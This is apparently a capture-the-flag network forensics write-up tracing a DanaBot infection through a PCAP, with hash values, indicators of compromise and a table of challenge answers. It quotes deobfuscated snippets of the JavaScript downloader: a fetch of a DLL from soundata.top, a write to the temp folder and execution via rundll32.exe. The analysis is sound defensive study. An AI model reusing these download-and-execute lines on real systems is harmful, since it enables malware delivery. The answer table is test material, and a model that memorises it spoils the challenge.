# DanaBot

**Category:** Network Forensics
**Tools:** Wireshark, Kali Linux, VirusTotal
**Techniques:** PCAP Analysis, HTTP Object Extraction, JavaScript Deobfuscation, Malware Analysis, IOC Extraction

## Challenge Overview

The objective of this challenge is to investigate a compromised machine by analyzing network traffic and identifying how the DanaBot malware gained initial access.

The investigation involves identifying the initial malicious file, deobfuscating its JavaScript code, tracing the second-stage payload download, and extracting relevant indicators of compromise (IOCs).

---

## 1. Initial PCAP Analysis

I started by opening the provided PCAP file in Wireshark.

**File:** `205-DanaBot.pcap`

Instead of immediately investigating the questions in numerical order, I decided to begin by identifying suspicious files transferred through HTTP.

I navigated to:

`File → Export Objects → HTTP`

While reviewing the exported HTTP objects, the first suspicious entry I noticed was:

| Attribute          | Value                      |
| ------------------ | -------------------------- |
| Host               | `portfolio.serveirc.com`   |
| Content Type       | `application/octet-stream` |
| Size               | 5,588 bytes                |
| Requested filename | `login.php`                |

The hostname looked suspicious, so I exported the file to my Downloads directory for further analysis.

## 2. Identifying the Initial Malicious File

I used the Linux `file` command to identify the actual file format.

```bash
file login.php
```

Output:

```text
login.php: JavaScript source, ASCII text, with very long lines (5558), with no line terminators
```

This was unusual because the file had a `.php` extension, but its actual contents were JavaScript.

To investigate further, I checked the corresponding packet in Wireshark.

### Following the HTTP Stream

I selected packet 11 and navigated to:

`Right-click → Follow → HTTP Stream`

The HTTP request was:

```http
GET /login.php HTTP/1.1
Host: portfolio.serveirc.com
```

However, the HTTP response contained an important header:

```http
Content-Type: application/octet-stream
Content-Disposition: attachment;filename=allegato_708.js
```

This revealed that the actual downloaded filename was:

**`allegato_708.js`**

The requested URL was `/login.php`, but the server instructed the browser to save the response as `allegato_708.js`.

This distinction helped identify the correct malicious artifact.

### Calculating the SHA-256 Hash

I renamed the exported file to its actual filename.

```bash
cp login.php allegato_708.js
```

Then calculated its hashes:

```bash
sha256sum allegato_708.js
md5sum allegato_708.js
```

Results:

**SHA-256:**

```text
847b4ad90b1daba2d9117a8e05776f3f902dda593fb1252289538acf476c4268
```

**MD5:**

```text
5daf53bf848bb4cda008a655bdecf425
```

### VirusTotal Analysis

I uploaded the file to VirusTotal for threat intelligence analysis.

**Detection result: 33/61 security vendors flagged the file as malicious.**

This provided additional evidence that the JavaScript file was malicious.

## 3. JavaScript Deobfuscation

After identifying the malicious JavaScript file, I examined its contents.

The script was heavily obfuscated, using:

- Encoded string arrays.
- Hexadecimal indexes.
- Base64 decoding.
- RC4-like decryption.
- Dynamically resolved JavaScript methods.

I used an online JavaScript deobfuscator to make the code easier to understand.

The deobfuscated code revealed several important operations.

### Identifying the Second-Stage Download

The script created an HTTP request using:

```javascript
var _0x5da57f = WScript.CreateObject("MSXML2.XMLHTTP");

_0x5da57f.Open(
    "GET",
    "http://soundata.top/resources.dll",
    false
);

_0x5da57f.Send();
```

This revealed that the script downloaded another malicious file from:

```text
http://soundata.top/resources.dll
```

### Understanding the File Creation Process

The script used:

```javascript
var _0x3c8952 = WScript.CreateObject("ADODB.Stream");
```

It then wrote the downloaded response body into a file.

The destination path was constructed using:

```javascript
new ActiveXObject("Scripting.FileSystemObject")
    .GetSpecialFolder(0x2)
```

`0x2` refers to the Windows temporary folder.

The script generated a random filename with the `.dll` extension:

```javascript
return _0x119065 + ".dll";
```

Therefore, the second-stage payload was saved under a randomly generated filename in the Windows temporary directory.

## 4. Identifying the Execution Process

The deobfuscated JavaScript revealed the following command:

```javascript
_0x1e16b0.Run(
    "rundll32.exe /B " + _0x44bdd9 + ",start",
    0x0,
    true
);
```

This showed that the downloaded DLL was executed using:

```text
rundll32.exe
```

The command invokes the DLL's exported `start` function.

The script also used Windows Script Host objects such as `WScript`, `MSXML2.XMLHTTP`, and `ADODB.Stream` to download, save, and execute the payload.

## 5. Extracting the Second-Stage Payload

Now that I knew the download URL, I returned to Wireshark.

I applied the following display filter:

```wireshark
http.request.uri contains "resources.dll"
```

The results revealed two important packets:

| Packet | Source         | Destination    | Description          |
| ------ | -------------- | -------------- | -------------------- |
| 250    | `10.2.14.101`  | `188.114.97.3` | GET `/resources.dll` |
| 9952   | `188.114.97.3` | `10.2.14.101`  | HTTP 200 OK          |

This confirmed that the compromised machine requested and received the second-stage payload.

### Exporting the DLL

I navigated to:

`File → Export Objects → HTTP`

I located the following entry:

| Attribute    | Value                      |
| ------------ | -------------------------- |
| Host         | `soundata.top`             |
| Content Type | `application/octet-stream` |
| Size         | Approximately 11 MB        |
| Filename     | `resources.dll`            |

I exported the file and saved it in my Downloads directory.

### Calculating the MD5 Hash

I used:

```bash
md5sum resources.dll
```

Output:

```text
e758e07113016aca55d9eda2b0ffeebe  resources.dll
```

This provided the MD5 hash of the second-stage payload.

---

## 6. Final Answers

| Question                                       | Answer                                                             |
| ---------------------------------------------- | ------------------------------------------------------------------ |
| Q1. Attacker IP during initial access          | `62.173.142.148`                                                   |
| Q2. Initial malicious file                     | `allegato_708.js`                                                  |
| Q3. SHA-256 of initial malicious file          | `847b4ad90b1daba2d9117a8e05776f3f902dda593fb1252289538acf476c4268` |
| Q4. Process used to execute the malicious file | `rundll32.exe`                                                     |
| Q5. Extension of the second malicious file     | `.dll`                                                             |
| Q6. MD5 of the second malicious file           | `e758e07113016aca55d9eda2b0ffeebe`                                 |

*Note: Q1 is based on the external source IP observed in the initial HTTP response. The remaining answers are based on the extracted files and deobfuscated JavaScript.*

## 7. Indicators of Compromise (IOCs)

| IOC Type                | Indicator                                                          |
| ----------------------- | ------------------------------------------------------------------ |
| Initial delivery IP     | `62.173.142.148`                                                   |
| Initial delivery domain | `portfolio.serveirc.com`                                           |
| Initial malicious file  | `allegato_708.js`                                                  |
| Initial file SHA-256    | `847b4ad90b1daba2d9117a8e05776f3f902dda593fb1252289538acf476c4268` |
| Second-stage domain     | `soundata.top`                                                     |
| Second-stage URL        | `http://soundata.top/resources.dll`                                |
| Second-stage server IP  | `188.114.97.3`                                                     |
| Second-stage file       | `resources.dll`                                                    |
| Second-stage file MD5   | `e758e07113016aca55d9eda2b0ffeebe`                                 |
| Execution process       | `rundll32.exe`                                                     |
| DLL export              | `start`                                                            |

---

## 8. Key Takeaways

Through this investigation, I learned:

- How to identify suspicious HTTP objects in Wireshark.
- Why the requested URL filename can differ from the actual downloaded filename.
- How to use HTTP streams to inspect request and response headers.
- How to identify obfuscated JavaScript and understand its behaviour.
- How Windows Script Host components can download and execute malicious payloads.
- How to trace second-stage payload downloads through network traffic.
- How to calculate SHA-256 and MD5 hashes for malware identification.
- How to correlate network evidence with execution behaviour.

**Conclusion:** The investigation revealed a multi-stage malware delivery chain involving an obfuscated JavaScript downloader, a remotely hosted DLL payload, and execution through `rundll32.exe`.